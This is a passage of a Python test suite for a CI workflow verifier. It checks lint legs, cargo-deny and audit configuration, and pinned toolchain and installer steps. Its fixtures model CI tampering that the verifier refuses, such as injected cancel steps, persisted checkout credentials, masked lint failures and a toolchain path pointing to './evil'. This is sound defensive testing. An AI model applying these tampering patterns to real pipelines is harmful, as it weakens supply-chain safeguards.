                errors = self.run_checks(ci, self.ssot, also=True)
                self.assertRefused(
                    errors, "is not its generated job (it differs at `if:`",
                    f"job {self.WATCHER!r} holds a write scope in a merge_group workflow",
                )

    def test_if_without_failure_refused(self) -> None:
        ci = self.mutate(f"    if: {verify_manifest.TEST_WATCHER_IF}\n", "    if: needs.changes.outputs.merge_group == 'true'\n")
        errors = self.run_checks(ci, self.ssot, also=True)
        self.assertRefused(errors, "is not its generated job (it differs at `if:`", "routes by event outside the phase markers")

    def test_merge_group_marker_read_outside_a_watcher_refused(self) -> None:
        ci = self.ci.replace(f"\n  {self.WATCHER}:\n", "\n  watch-e2e:\n", 1)
        errors = self.run_checks(ci, self.ssot, also=True)
        self.assertRefused(errors, "routes by event outside the phase markers", "holds a write scope in a merge_group workflow")

    def test_marker_output_drift_refused(self) -> None:
        old = "      merge_group: ${{ github.event_name == 'merge_group' }}\n"
        self.assertEqual(self.ci.count(old), 1)
        for value in ("${{ true }}", "${{ github.event_name != 'pull_request' }}"):
            with self.subTest(value=value):
                errors = self.run_checks(self.ci.replace(old, f"      merge_group: {value}\n"), self.ssot)
                self.assertRefused(errors, "`changes` output 'merge_group' must be exactly")

    def test_needs_drift_refused(self) -> None:
        ci = self.mutate("    needs: [changes, e2e]\n", "    needs: [changes, e2e, test-run]\n")
        self.assertRefused(self.run_checks(ci, self.ssot), "is not its generated job (it differs at `needs:`")

    def test_cancel_on_an_unproven_red_refused(self) -> None:
        gate = "        if: steps.proof.outputs.cancel == 'true'\n"
        for old, new, step in (
            (gate, "", 3),
            (gate, "        if: steps.proof.outputs.cancel != 'false'\n", 3),
            (gate, "        if: always()\n", 3),
            ("--proven-test-red\n", "--decide\n", 2),
            ("        id: proof\n", "        id: proof\n        continue-on-error: true\n", 2),
            ("          PRODUCER: 'e2e'\n", "          PRODUCER: 'test-run'\n", 2),
        ):
            with self.subTest(old=old, new=new):
                self.assertRefused(self.run_checks(self.mutate(old, new), self.ssot), f"is not its generated job (it differs at step {step})")

    def test_extra_step_refused(self) -> None:
        ci = self.mutate("    steps:\n", "    steps:\n      - run: gh run cancel \"$GITHUB_RUN_ID\"\n")
        self.assertRefused(self.run_checks(ci, self.ssot), "is not its generated job (it differs at `steps:`")

    def test_unpinned_checkout_refused(self) -> None:
        for old, new in (
            ("            .github/ci/rerun_policy.py\n", "            .github/ci/\n"),
            ("persist-credentials: false", "persist-credentials: true"),
            ("actions/checkout@", "actions/checkout@v4 # "),
        ):
            with self.subTest(new=new):
                self.assertRefused(self.run_checks(self.mutate(old, new), self.ssot), "is not its generated job (it differs at step 1)")

    def test_leg_rule_must_pick_only_the_producer(self) -> None:
        ci = self.ci + "  impostor:\n    name: e2e (impostor)\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo\n"
        self.assertRefused(self.run_checks(ci, self.ssot), "the leg rule over 'e2e' picks")

    def test_producer_must_be_a_tests_phase_job(self) -> None:
        ssot = dict(self.ssot, test_watchers=[*self.ssot["test_watchers"], "fmt"])
        self.assertRefused(self.run_checks(self.ci, ssot), "'fmt' is not a tests-phase job", "'cancel-on-test-red-fmt' is missing")
        ssot = dict(self.ssot, test_watchers=[*self.ssot["test_watchers"], "no-such-job"])
        self.assertRefused(self.run_checks(self.ci, ssot), "'no-such-job' is not a ci.yml producer job")

    def test_malformed_ssot_refused(self) -> None:
        for bad, needle in (
            ([], "must be a non-empty list"),
            ("e2e", "must be a non-empty list"),
            (["e2e", "e2e"], "more than once"),
            (["e2e", 3], "is not a job id"),
            (["e2e "], "is not a job id"),
            (["${{ x }}"], "is not a job id"),
        ):
            with self.subTest(bad=bad):
                self.assertRefused(self.run_checks(self.ci, dict(self.ssot, test_watchers=bad)), needle)
        self.assertRefused(self.run_checks(self.ci, dict(self.ssot, extra=[])), "top level must be an object")

    def test_absent_list_admits_no_watcher(self) -> None:
        ssot = {k: v for k, v in self.ssot.items() if k != "test_watchers"}
        self.assertRefused(self.run_checks(self.ci, ssot), f"job {self.WATCHER!r} is not a generated test watcher")

    def test_grants_derive_from_the_ssot(self) -> None:
        self.assertEqual(
            set(verify_manifest.test_watcher_grants(self.ssot["test_watchers"])),
            {("ci.yml", verify_manifest.TEST_WATCHER_PREFIX + p, "actions") for p in self.ssot["test_watchers"]},
        )
        self.assertFalse(any(jid and jid.startswith(verify_manifest.TEST_WATCHER_PREFIX) for _, jid, _ in verify_manifest.WRITE_GRANTS))

    def test_proof_reads_the_producer_context(self) -> None:
        """A named producer's watcher passes its context name, the name the
        job listing reports, never the job id."""
        self.assertIn(
            "PRODUCER: 'seal-modset (vendored emit model)'",
            self.block(verify_manifest.TEST_WATCHER_PREFIX + "seal-modset-vendored"),
        )


_WC_CLAIMS = """\
cells:
  - package: ipe-runtime-rust
    target: lib
    platform: wasm32-unknown-unknown
    features: [wasm-client, debugger]
    owner: wasm-floor
    expect_tests: 3
  - package: ipe-runtime-rust
    target: {test: wasm_dom_paint}
    platform: wasm32-unknown-unknown
    features: [wasm-client]
    owner: wasm-floor
    expect_tests: 2
"""
_WC_ROOT = '[workspace]\nmembers = ["rt"]\n'
_WC_RT = '[package]\nname = "ipe-runtime-rust"\n\n[features]\ndefault = []\njson = []\nwasm-client = []\ndebugger = []\n'
_WC_GUARD = "        if: needs.changes.outputs.release_only != 'true'\n"
_WC_P = "cargo %s -p ipe-runtime-rust --target wasm32-unknown-unknown"
_WC_BUILD_B = _WC_P % "build" + " --no-default-features --features wasm-client,debugger"
_WC_BUILD_D = _WC_P % "build" + " --features json"
_WC_LEG_A = _WC_P % "clippy" + " --features wasm-client --all-targets -- -D warnings"
_WC_LEG_B = _WC_P % "clippy" + " --no-default-features --features wasm-client,debugger --all-targets -- -D warnings"
_WC_LEG_D = _WC_P % "clippy" + " --features json --lib -- -D warnings"


def _wc_step(run: str, extra: str = "") -> str:
    return f"      - {_WC_GUARD[8:]}{extra}        run: {run}\n"


def _wc_ci(*steps: str) -> str:
    return (
        "name: ci\non: [push]\njobs:\n  wasm-floor:\n    runs-on: ubuntu-latest\n    steps:\n"
        + "".join(steps)
    )


_WC_OK = (_wc_step(_WC_BUILD_B), _wc_step(_WC_BUILD_D), _wc_step(_WC_LEG_A), _wc_step(_WC_LEG_B), _wc_step(_WC_LEG_D))


class TestWasmClippyLegs(unittest.TestCase):
    """Check 25: every wasm32 build and test feature set has a `-D warnings` lint leg."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.repo = self._tmp.name
        self.root = os.path.join(self.repo, ".github")
        for rel, text in (
            ("Cargo.toml", _WC_ROOT),
            ("rt/Cargo.toml", _WC_RT),
            (".github/ci/test-claims.yml", _WC_CLAIMS),
        ):
            _write(os.path.join(self.repo, rel), text)

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def errors(self, *steps: str) -> list[str]:
        _write(os.path.join(self.root, "workflows", "ci.yml"), _wc_ci(*steps))
        errors: list[str] = []
        check_wasm_clippy_legs(_load(self.root, errors), errors)
        return errors

    def assertRefused(self, steps: tuple[str, ...], needle: str) -> None:
        errors = self.errors(*steps)
        self.assertTrue(any(needle in e and e.startswith("check 25:") for e in errors), f"expected {needle!r} in {errors}")

    def test_valid_legs_pass(self) -> None:
        self.assertEqual(self.errors(*_WC_OK), [])

    def test_wasm_clippy_legs_accept_current_tree(self) -> None:
        errors: list[str] = []
        check_wasm_clippy_legs(_load(verify_manifest.REPO_ROOT, errors), errors)
        self.assertEqual(errors, [])

    def test_wasm_claim_cell_without_clippy_leg_refused(self) -> None:
        steps = tuple(s for s in _WC_OK if _WC_LEG_B not in s)
        self.assertRefused(steps, "test cell ipe-runtime-rust lib wasm32-unknown-unknown ['debugger', 'wasm-client'] has no")

    def test_wasm_build_leg_without_clippy_refused(self) -> None:
        steps = tuple(s for s in _WC_OK if _WC_LEG_D not in s)
        self.assertRefused(steps, f"`{_WC_BUILD_D}` has no `cargo clippy` leg")

    def test_wasm_clippy_leg_without_deny_refused(self) -> None:
        for tail in (" -- -W warnings", "", " -- -D warnings -A clippy::all"):
            with self.subTest(tail=tail):
                leg = _WC_LEG_A.replace(" -- -D warnings", tail)
                steps = tuple(_wc_step(leg) if _WC_LEG_A in s else s for s in _WC_OK)
                self.assertRefused(steps, "a lint leg passes exactly `-- -D warnings`")
                self.assertRefused(steps, "test cell ipe-runtime-rust test:wasm_dom_paint")

    def test_wasm_clippy_leg_continue_on_error_refused(self) -> None:
        steps = tuple(_wc_step(_WC_LEG_A, "        continue-on-error: true\n") if _WC_LEG_A in s else s for s in _WC_OK)
        self.assertRefused(steps, "carries `continue-on-error`")
        self.assertRefused(steps, "test cell ipe-runtime-rust test:wasm_dom_paint")

    def test_wasm_job_continue_on_error_refused(self) -> None:
        _write(os.path.join(self.root, "workflows", "ci.yml"), _wc_ci(*_WC_OK).replace(
            "    runs-on: ubuntu-latest\n", "    runs-on: ubuntu-latest\n    continue-on-error: true\n"))
        errors: list[str] = []
        check_wasm_clippy_legs(_load(self.root, errors), errors)
        self.assertTrue(any("job 'wasm-floor' carries `continue-on-error`" in e for e in errors), errors)

    def test_wasm_clippy_leg_masked_or_guarded_refused(self) -> None:
        for step, needle in (
            (_wc_step(_WC_LEG_A + " || true"), "is not the step's whole `run:`"),
            (f"      - if: always()\n        run: {_WC_LEG_A}\n", "only the release-only guard"),
            (_wc_step(_WC_LEG_A, "        env:\n          RUSTFLAGS: --cap-lints=allow\n"), "carries `env:`"),
        ):
            with self.subTest(needle=needle):
                steps = tuple(step if _WC_LEG_A in s else s for s in _WC_OK)
                self.assertRefused(steps, needle)

    def test_wasm_clippy_leg_feature_mismatch_refused(self) -> None:
        leg = _WC_LEG_B.replace("wasm-client,debugger", "wasm-client")
        steps = tuple(_wc_step(leg) if _WC_LEG_B in s else s for s in _WC_OK)
        self.assertRefused(steps, "test cell ipe-runtime-rust lib wasm32-unknown-unknown")
        self.assertRefused(steps, f"`{_WC_BUILD_B}` has no `cargo clippy` leg")

    def test_wasm_clippy_leg_without_all_targets_refused(self) -> None:
        leg = _WC_LEG_A.replace("--all-targets", "--lib")
        steps = tuple(_wc_step(leg) if _WC_LEG_A in s else s for s in _WC_OK)
        self.assertRefused(steps, "test cell ipe-runtime-rust test:wasm_dom_paint")

    def test_wasm_default_features_join_the_effective_set(self) -> None:
        # A cell compiles with its package's defaults on; a `--no-default-features`
        # leg drops them, so once `default` gains a feature that leg no longer
        # lints the cell's cfg set, while a default-on leg still does.
        _write(os.path.join(self.repo, "rt/Cargo.toml"), _WC_RT.replace("default = []", 'default = ["json"]'))
        errors = self.errors(*_WC_OK)
        self.assertTrue(
            any(e.startswith("check 25: test cell ipe-runtime-rust lib wasm32-unknown-unknown") for e in errors),
            errors,
        )
        self.assertFalse(any("test:wasm_dom_paint" in e for e in errors), errors)

    def test_missing_lint_job_refused(self) -> None:
        _write(os.path.join(self.root, "workflows", "ci.yml"), _wc_ci(*_WC_OK).replace("wasm-floor:", "other:"))
        errors: list[str] = []
        check_wasm_clippy_legs(_load(self.root, errors), errors)
        self.assertTrue(any("has no `wasm-floor` job" in e for e in errors), errors)


_RCA_PG = "cargo clippy -p ipe-runtime-rust --features full,db-postgres --all-targets -- -D warnings"


class TestRuntimeClippyAllTargets(unittest.TestCase):
    """Check 26: every host `cargo clippy` of the runtime lints every target."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.root = self._tmp.name

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def errors(self, run: str, local: list[str]) -> list[str]:
        step = "\n".join(f"          {line}" for line in run.split("\n"))
        _write(
            os.path.join(self.root, "workflows", "ci.yml"),
            "on: push\njobs:\n  lint:\n    runs-on: ubuntu-latest\n    steps:\n"
            f"      - run: |\n{step}\n",
        )
        errors: list[str] = []
        wfs = _load(self.root, errors)
        found: list[str] = []
        check_runtime_clippy_all_targets(wfs, [{"context": "rt", "local": {"run": local}}], found)
        return found

    def test_all_targets_rows_admitted(self) -> None:
        self.assertEqual(self.errors(_RCA_PG, [_RCA_PG]), [])
        joined = "cargo clippy -p ipe-runtime-rust \\\n  --features db-postgres --all-targets -- -D warnings"
        self.assertEqual(self.errors(joined, []), [])

    def test_library_only_row_refused_in_every_package_spelling(self) -> None:
        for selector in ("-p ipe-runtime-rust", "-pipe-runtime-rust", "--package ipe-runtime-rust", "--package=ipe-runtime-rust"):
            row = f"cargo clippy {selector} --features full,db-postgres -- -D warnings"
            for run, local, where in ((row, [], "ci.yml job `lint`"), (_RCA_PG, [row], "manifest `rt` local.run")):
                errors = self.errors(run, local)
                self.assertEqual(len(errors), 1, (selector, errors))
                self.assertTrue(errors[0].startswith(f"check 26: {where}"), errors)

    def test_all_targets_after_the_separator_refused(self) -> None:
        row = "cargo clippy -p ipe-runtime-rust -- --all-targets -D warnings"
        self.assertEqual(len(self.errors(row, [])), 1)

    def test_continued_line_and_toolchain_refused(self) -> None:
        joined = "cargo +1.98.1 clippy \\\n  -p ipe-runtime-rust --features db-postgres -- -D warnings"
        self.assertEqual(len(self.errors(joined, [])), 1)

    def test_other_package_and_cross_target_rows_not_held(self) -> None:
        rows = [
            "cargo clippy -p ipe --features full -- -D warnings",
            "cargo clippy -p ipe-runtime-rust --target wasm32-unknown-unknown --lib -- -D warnings",
            "cargo build -p ipe-runtime-rust --lib",
            "cargo clippy --workspace --exclude ipe-runtime-rust -- -D warnings",
            "cargo clippy -p ipe-runtime-rust --target=wasm32-wasip1 --lib -- -D warnings",
        ]
        self.assertEqual(self.errors("\n".join(rows), rows), [])

    def test_a_host_target_row_is_held(self) -> None:
        for target in ("--target x86_64-unknown-linux-gnu", "--target=aarch64-apple-darwin",
                       "--target wasm32-unknown-unknown --target x86_64-unknown-linux-gnu"):
            row = f"cargo clippy -p ipe-runtime-rust {target} --lib -- -D warnings"
            self.assertEqual(len(self.errors(row, [])), 1, row)

    def test_a_row_naming_no_package_reaches_the_runtime(self) -> None:
        for row in ("cargo clippy --workspace -- -D warnings", "cargo clippy -- -D warnings",
                    "cargo clippy --workspace --exclude ipe -- -D warnings"):
            self.assertEqual(len(self.errors(row, [])), 1, row)

    def test_a_clippy_after_another_command_is_read(self) -> None:
        for row in ("cargo build -p ipe && cargo clippy -p ipe-runtime-rust -- -D warnings",
                    "true;cargo clippy -p ipe-runtime-rust -- -D warnings",
                    "(cargo clippy -p ipe-runtime-rust -- -D warnings)"):
            self.assertEqual(len(self.errors(row, [])), 1, row)

    def test_an_unsplittable_clippy_line_is_refused(self) -> None:
        row = "cargo clippy -p ipe-runtime-rust --features 'db -- -D warnings"
        errors = self.errors(_RCA_PG, [row])
        self.assertEqual(len(errors), 1, errors)
        self.assertIn("cannot be split", errors[0])

    def test_runtime_clippy_rows_accept_current_tree(self) -> None:
        errors: list[str] = []
        wfs = _load(verify_manifest.REPO_ROOT, errors)
        manifest = verify_manifest.read_manifest(verify_manifest.MANIFEST)
        entries = manifest.get("checks") if isinstance(manifest, dict) else None
        check_runtime_clippy_all_targets(wfs, entries, errors)
        self.assertEqual(errors, [])


_DG_GRAPH = """\
[graph]
all-features = false
no-default-features = false
features = ["full", "wasi_run"]
"""


class TestDenyGraphCoversRelease(unittest.TestCase):
    """Check 28: `deny.toml [graph]` names `full` and every release feature,
    explicitly, all-target and unpruned."""

    def errors(self, deny: str | None) -> list[str]:
        with tempfile.TemporaryDirectory() as repo:
            if deny is not None:
                _write(os.path.join(repo, "deny.toml"), deny)
            errors: list[str] = []
            verify_manifest.check_deny_graph_covers_release(errors, root=os.path.join(repo, ".github"))
            return errors

    def assertRefused(self, deny: str | None, needle: str) -> None:
        errors = self.errors(deny)
        self.assertTrue(any(needle in e for e in errors), f"expected {needle!r} in {errors}")

    def test_valid_passes(self) -> None:
        self.assertEqual(self.errors(_DG_GRAPH), [])

    def test_repo_passes(self) -> None:
        errors: list[str] = []
        verify_manifest.check_deny_graph_covers_release(errors)
        self.assertEqual(errors, [])

    def test_missing_release_feature_refused(self) -> None:
        self.assertRefused(_DG_GRAPH.replace(', "wasi_run"', ""), "lacks 'wasi_run'")

    def test_missing_full_refused(self) -> None:
        self.assertRefused(_DG_GRAPH.replace('"full", ', ""), "lacks 'full'")

    def test_every_release_feature_is_required(self) -> None:
        with mock.patch.object(verify_manifest.release_build, "RELEASE_FEATURE", "wasi_run,extra"):
            self.assertRefused(_DG_GRAPH, "lacks 'extra'")

    def test_all_features_true_refused(self) -> None:
        self.assertRefused(_DG_GRAPH.replace("all-features = false", "all-features = true"), "`[graph].all-features`")

    def test_all_features_absent_refused(self) -> None:
        self.assertRefused(_DG_GRAPH.replace("all-features = false\n", ""), "`[graph].all-features`")

    def test_no_default_features_true_refused(self) -> None:
        self.assertRefused(
            _DG_GRAPH.replace("no-default-features = false", "no-default-features = true"),
            "`[graph].no-default-features`",
        )

    def test_targets_refused(self) -> None:
        self.assertRefused(_DG_GRAPH + 'targets = ["x86_64-unknown-linux-gnu"]\n', "`[graph].targets` narrows")

    def test_exclude_refused(self) -> None:
        self.assertRefused(_DG_GRAPH + 'exclude = ["wasmtime"]\n', "`[graph].exclude` narrows")

    def test_no_graph_refused(self) -> None:
        self.assertRefused("[advisories]\nignore = []\n", "no `[graph]` table")

    def test_top_level_graph_scope_refused(self) -> None:
        for key in ('exclude = ["wasmtime"]', 'targets = ["x86_64-unknown-linux-gnu"]', 'features = ["full"]'):
            with self.subTest(key=key):
                self.assertRefused(key + "\n" + _DG_GRAPH, f"top-level `{key.split()[0]}` is outside")

    def test_graph_key_outside_the_closed_set_refused(self) -> None:
        self.assertRefused(_DG_GRAPH + "exclude-unpublished = true\n", "`[graph].exclude-unpublished` is outside")

    def test_policy_tables_and_exclude_dev_pass(self) -> None:
        text = _DG_GRAPH + "exclude-dev = true\n[advisories]\n[licenses]\n[bans]\n[sources]\n[output]\n"
        self.assertEqual(self.errors(text), [])

    def test_non_list_features_refused(self) -> None:
        self.assertRefused(_DG_GRAPH.replace('["full", "wasi_run"]', '"full"'), "must be a list of strings")

    def test_missing_or_unreadable_deny_toml_refused(self) -> None:
        self.assertRefused(None, "deny.toml is missing")
        self.assertRefused("[graph\n", "deny.toml is unreadable")


class TestAuditIgnoresEqual(unittest.TestCase):
    """Check 29: .cargo/audit.toml ignores deny.toml's RUSTSEC ids plus the
    lockfile-only ones, each lockfile-only id's package still locked."""

    def errors(
        self,
        deny: str,
        audit: str,
        lockfile_only: dict[str, str] | None = None,
        lock: str | None = None,
    ) -> list[str]:
        with tempfile.TemporaryDirectory() as repo:
            _write(os.path.join(repo, "deny.toml"), deny)
            _write(os.path.join(repo, ".cargo", "audit.toml"), audit)
            if lock is not None:
                _write(os.path.join(repo, "Cargo.lock"), lock)
            errors: list[str] = []
            verify_manifest.check_audit_ignores_equal(
                errors, root=os.path.join(repo, ".github"), lockfile_only=lockfile_only or {}
            )
            return errors

    @staticmethod
    def ignores(*entries: str) -> str:
        return "[advisories]\nignore = [\n" + "".join(f"    {e},\n" for e in entries) + "]\n"

    def assertRefused(
        self,
        deny: str,
        audit: str,
        needle: str,
        lockfile_only: dict[str, str] | None = None,
        lock: str | None = None,
    ) -> None:
        errors = self.errors(deny, audit, lockfile_only, lock)
        self.assertTrue(any(needle in e for e in errors), f"expected {needle!r} in {errors}")

    _LOCK = 'version = 4\n\n[[package]]\nname = "rkyv"\nversion = "0.7.46"\n'
    _ONLY = {"RUSTSEC-2026-0235": "rkyv"}

    def test_lockfile_only_id_in_audit_alone_passes(self) -> None:
        deny = self.ignores('"RUSTSEC-2023-0071"')
        audit = self.ignores('"RUSTSEC-2023-0071"', '"RUSTSEC-2026-0235"')
        self.assertEqual(self.errors(deny, audit, self._ONLY, self._LOCK), [])

    def test_lockfile_only_id_missing_from_audit_refused(self) -> None:
        deny = self.ignores('"RUSTSEC-2023-0071"')
        self.assertRefused(
            deny, deny, ".cargo/audit.toml does not ignore ['RUSTSEC-2026-0235']", self._ONLY, self._LOCK
        )

    def test_lockfile_only_id_also_in_deny_refused(self) -> None:
        both = self.ignores('"RUSTSEC-2026-0235"')
        self.assertRefused(both, both, "never both", self._ONLY, self._LOCK)

    def test_lockfile_only_id_whose_package_left_the_lock_refused(self) -> None:
        audit = self.ignores('"RUSTSEC-2026-0235"')
        lock = 'version = 4\n\n[[package]]\nname = "rust_decimal"\nversion = "1.42.1"\n'
        self.assertRefused(self.ignores(), audit, "names `rkyv`, which Cargo.lock no longer records", self._ONLY, lock)

    def test_lockfile_only_with_unreadable_lock_refused(self) -> None:
        audit = self.ignores('"RUSTSEC-2026-0235"')
        self.assertRefused(self.ignores(), audit, "Cargo.lock is missing", self._ONLY, None)
        self.assertRefused(self.ignores(), audit, "Cargo.lock is unreadable", self._ONLY, "[[package\n")
        self.assertRefused(self.ignores(), audit, "no `[[package]]` list", self._ONLY, "version = 4\n")

    def test_lockfile_only_key_not_a_rustsec_id_refused(self) -> None:
        audit = self.ignores('"RUSTSEC-2026-0235"')
        only = {"RUSTSEC-2026-0235": "rkyv", "GHSA-xxxx": "rkyv"}
        self.assertRefused(self.ignores(), audit, "lockfile-only id 'GHSA-xxxx' is not a RUSTSEC id", only, self._LOCK)

    def test_repo_lockfile_only_ids_stay_out_of_deny(self) -> None:
        """The repo's lockfile-only set is disjoint from deny.toml and live."""
        self.assertTrue(verify_manifest.AUDIT_LOCKFILE_ONLY_IGNORES)
        errors: list[str] = []
        verify_manifest.check_audit_ignores_equal(errors, lockfile_only=dict(verify_manifest.AUDIT_LOCKFILE_ONLY_IGNORES))
        self.assertEqual(errors, [])

    def test_equal_sets_pass(self) -> None:
        a, b = '"RUSTSEC-2023-0071"', '"RUSTSEC-2026-0543"'
        self.assertEqual(self.errors(self.ignores(a, b), self.ignores(b, a)), [])

    def test_table_form_counts_as_its_id(self) -> None:
        deny = self.ignores('{ id = "RUSTSEC-2023-0071", reason = "no fix" }')
        self.assertEqual(self.errors(deny, self.ignores('"RUSTSEC-2023-0071"')), [])

    def test_repo_passes(self) -> None:
        errors: list[str] = []
        verify_manifest.check_audit_ignores_equal(errors)
        self.assertEqual(errors, [])

    def test_id_only_in_deny_refused(self) -> None:
        deny = self.ignores('"RUSTSEC-2023-0071"', '"RUSTSEC-2025-0141"')
        self.assertRefused(
            deny, self.ignores('"RUSTSEC-2023-0071"'), ".cargo/audit.toml does not ignore ['RUSTSEC-2025-0141']"
        )

    def test_id_only_in_audit_refused(self) -> None:
        audit = self.ignores('"RUSTSEC-2023-0071"', '"RUSTSEC-2026-0459"')
        self.assertRefused(
            self.ignores('"RUSTSEC-2023-0071"'), audit, ".cargo/audit.toml ignores ['RUSTSEC-2026-0459']"
        )

    def test_unparseable_entry_refused_never_skipped(self) -> None:
        for entry in ('"GHSA-xxxx-yyyy-zzzz"', '"RUSTSEC-23-71"', "{ reason = \"no id\" }", "7"):
            with self.subTest(entry=entry):
                self.assertRefused(
                    self.ignores(entry), self.ignores(), "is not a RUSTSEC id"
                )
                self.assertRefused(
                    self.ignores(), self.ignores(entry), "is not a RUSTSEC id"
                )

    def test_non_list_ignore_refused(self) -> None:
        self.assertRefused('[advisories]\nignore = "RUSTSEC-2023-0071"\n', self.ignores(), "must be a list")

    def test_unreadable_side_refused(self) -> None:
        self.assertRefused("[advisories\n", self.ignores(), "deny.toml is unreadable")


_STALE_FLAGS = " ".join(f"-D {c}" for c in verify_manifest.DENY_STALE_EXEMPTION_CODES)
_DENY_LINE = f"cargo deny check {_STALE_FLAGS} advisories bans licenses sources"


class TestDenyRefusesStaleExemptions(unittest.TestCase):
    """Check 31: every `cargo deny check` denies each stale-exemption code."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.root = self._tmp.name

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def errors(self, run: str, local: list[object]) -> list[str]:
        step = "\n".join(f"          {line}" for line in run.split("\n"))
        _write(
            os.path.join(self.root, "workflows", "security.yml"),
            "on: push\njobs:\n  cargo-deny:\n    runs-on: ubuntu-latest\n    steps:\n"
            f"      - run: |\n{step}\n",
        )
        errors: list[str] = []
        wfs = _load(self.root, errors)
        found: list[str] = []
        verify_manifest.check_deny_refuses_stale_exemptions(wfs, [{"context": "cargo-deny", "local": {"run": local}}], found)
        return found

    def test_every_code_denied_passes(self) -> None:
        self.assertEqual(self.errors(_DENY_LINE, [_DENY_LINE]), [])

    def test_glued_and_long_spellings_pass(self) -> None:
        codes = verify_manifest.DENY_STALE_EXEMPTION_CODES
        spelled = " ".join(
            (f"-D{c}", f"--deny {c}", f"--deny={c}")[i % 3] for i, c in enumerate(codes)
        )
        line = f"cargo-deny check {spelled} advisories"
        self.assertEqual(self.errors(line, [{"cmd": line, "differs": "x"}]), [])

    def test_bare_check_refused_in_workflow_and_manifest(self) -> None:
        bare = "cargo deny check advisories bans licenses sources"
        for run, local, where in ((bare, [], "security.yml job `cargo-deny`"), (_DENY_LINE, [bare], "manifest `cargo-deny`")):
            with self.subTest(where=where):
                errors = self.errors(run, local)
                self.assertEqual(len(errors), 1, errors)
                self.assertTrue(errors[0].startswith(f"check 31: {where}"), errors)
                self.assertIn("advisory-not-detected", errors[0])

    def test_each_code_dropped_alone_refused(self) -> None:
        for code in verify_manifest.DENY_STALE_EXEMPTION_CODES:
            with self.subTest(code=code):
                line = _DENY_LINE.replace(f"-D {code} ", "")
                self.assertNotEqual(line, _DENY_LINE)
                errors = self.errors(line, [])
                self.assertEqual(len(errors), 1, errors)
                self.assertIn(f"['{code}']", errors[0])

    def test_relevel_refused(self) -> None:
        for extra in ("-A advisory-not-detected", "-Wunused-wrapper", "--allow=denied", "--warn warnings"):
            with self.subTest(extra=extra):
                errors = self.errors(f"{_DENY_LINE} {extra}", [])
                self.assertEqual(len(errors), 1, errors)
                self.assertIn("re-levels", errors[0])

    def test_chained_and_path_spellings_refused(self) -> None:
        for run in (
            "true && cargo deny check advisories",
            "/usr/local/bin/cargo-deny check bans",
            "cargo deny --log-level warn check sources",
            "cargo +1.95 deny check advisories",
            "cargo --locked deny check bans",
            "RUST_LOG=warn cargo deny check licenses",
            "env FOO=1 cargo-deny check sources",
            "timeout 600 ~/.cargo/bin/cargo deny check advisories",
        ):
            with self.subTest(run=run):
                self.assertEqual(len(self.errors(f"{_DENY_LINE}\n{run}", [])), 1)

    def test_non_check_deny_lines_pass(self) -> None:
        for run in ("cargo deny fetch", "cargo install --locked cargo-deny", "cargo deny list"):
            with self.subTest(run=run):
                self.assertEqual(self.errors(f"{_DENY_LINE}\n{run}", []), [])

    def test_unsplittable_deny_line_refused(self) -> None:
        errors = self.errors(_DENY_LINE, ["cargo deny check 'advisories"])
        self.assertEqual(len(errors), 1, errors)
        self.assertIn("cannot be split", errors[0])

    def test_no_workflow_deny_check_refused(self) -> None:
        errors = self.errors("cargo deny fetch", [_DENY_LINE])
        self.assertEqual(len(errors), 1, errors)
        self.assertIn("no workflow runs `cargo deny check`", errors[0])

    def test_current_tree_passes(self) -> None:
        errors: list[str] = []
        wfs = _load(verify_manifest.REPO_ROOT, errors)
        manifest = verify_manifest.read_manifest(verify_manifest.MANIFEST)
        entries = manifest.get("checks") if isinstance(manifest, dict) else None
        verify_manifest.check_deny_refuses_stale_exemptions(wfs, entries, errors)
        self.assertEqual(errors, [])


_REAL_REPO = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
_INSTALL = "taiki-e/install-action@4cef1412cce204788f482e778a0b9187f9626a29"
_TOOLCHAIN_STEP = "- uses: ./.github/actions/rust-toolchain-pinned\n"
_TOOLCHAIN_TOML = '[toolchain]\nchannel = "1.98.1"\ncomponents = ["clippy"]\ntargets = ["wasm32-wasip1"]\n'


def _install_step(with_: str = "tool: cargo-deny@0.20.2\nfallback: none\n", uses: str = _INSTALL) -> str:
    return f"- uses: {uses}\n  with:\n" + textwrap.indent(with_, "    ")


class TestToolchainAndInstallPreToolShapes(unittest.TestCase):
    """A `.github/ci` tool may follow the pinned Rust toolchain action (no
    `with:`, its body pinned, a closed `rust-toolchain.toml`) and the pinned
    tool installer (an exact `name@X.Y.Z`, `fallback: none`); every other
    spelling of either is outside the closed shapes."""

    def setUp(self) -> None:
        self._tmpdir = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmpdir.cleanup)
        self.fx = WorkflowFixture(self._tmpdir.name)
        with open(os.path.join(_REAL_REPO, ".github", "actions", "rust-toolchain-pinned", "action.yml"), encoding="utf-8") as f:
            self.action = f.read()
        self.fx.composite("rust-toolchain-pinned", self.action)
        self.toml(_TOOLCHAIN_TOML)

    def toml(self, text: str, name: str = "rust-toolchain.toml") -> None:
        _write(os.path.join(self.fx.repo, name), text)

    def errors(self, pre: str) -> list[str]:
        self.fx.workflow("t.yml", _job(f"- uses: {_CHECKOUT}\n" + pre + _run("Verify", _TOOL)))
        return self.fx.errors()

    def assertAccepted(self, pre: str) -> None:
        self.assertEqual(self.errors(pre), [])

    def assertRefused(self, pre: str) -> None:
        errors = self.errors(pre)
        self.assertTrue(
            any("step 'Verify'" in e and "outside the closed pre-tool shapes" in e for e in errors), errors
        )

    def test_toolchain_and_installer_then_the_tool_pass(self) -> None:
        self.assertAccepted(_TOOLCHAIN_STEP + _install_step())

    def test_the_live_toolchain_file_is_closed(self) -> None:
        self.assertIsNone(verify_manifest.toolchain_file_refusal(_REAL_REPO))

    def test_toolchain_with_inputs_or_env_is_refused(self) -> None:
        for extra in ("  with:\n    targets: x86_64-unknown-linux-musl\n", "  env:\n    RUSTUP_HOME: /tmp\n"):
            with self.subTest(extra=extra):
                self.assertRefused(_TOOLCHAIN_STEP + extra)

    def test_toolchain_file_outside_the_closed_shape_is_refused(self) -> None:
        for text in (
            '[toolchain]\nchannel = "1.98.1"\npath = "./evil"\n',
            '[toolchain]\nchannel = "stable"\n',
